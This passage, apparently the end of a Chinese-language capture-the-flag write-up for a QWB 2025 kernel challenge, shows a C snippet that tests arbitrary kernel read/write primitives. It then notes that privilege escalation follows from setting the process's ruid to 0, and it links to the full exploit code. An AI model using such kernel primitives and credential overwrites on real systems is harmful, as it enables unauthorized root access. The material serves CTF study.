    EQ(addr, 0);
    wk64(addr, 0x4141414141414141);
    uint64_t readb = rk64(addr);
    kfree(addr, 8);
    printf("[*] read back: 0x%llx\n", readb);
    NEQ(readb, 0x4141414141414141);
    SUCCESS("kr/w test passed!");
```

![](./images/07.webp)

于是成功通关。下面是在当前进程的bsdinfo里把ruid改成0，就能直接提权了。

完整代码：

[qwb 2025 nostalic real wp](https://gist.github.com/lbr77/4f7200e59107a8df8308d24949cc34b4)

qwb 2025 nostalic real wp · GitHub
